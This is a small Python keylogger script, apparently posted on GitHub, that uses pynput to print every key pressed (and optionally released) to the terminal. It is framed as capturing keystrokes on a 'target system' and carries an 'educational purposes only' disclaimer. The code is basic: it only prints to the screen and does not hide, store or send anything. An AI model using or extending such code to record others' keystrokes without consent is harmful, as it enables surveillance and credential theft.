"""
Author: @mydoghaslice
Date: December 2026
Description: As the name suggests this is a program that when running will capture the keystrokes of the target system on hopefully any application
"""

from pynput import keyboard
import argparse

def parsing():
    parser = argparse.ArgumentParser(prog="Python Keylogger", description="This is a program that logs keystrokes, the creater @mydoghaslice (GitHub) is not responsible for any misuse of the product. For educational purposes ONLY.", epilog="Usage example: ")

    parser.add_argument("-r", "--release", help="This flag enables 'verbose mode' where every key pressed AND released is printed to the terminal ",action="store_true")

    return parser.parse_args()

def on_press(key):
    print(f"Key pressed: {key}")

def on_release(key):
    print(f"Key released: {key}")

def main():
    args = parsing()

    if args.release:
        listener = keyboard.Listener(on_press=on_press, on_release=on_release)
    else:
        listener = keyboard.Listener(on_press=on_press)

    listener.start()
    listener.join()

main()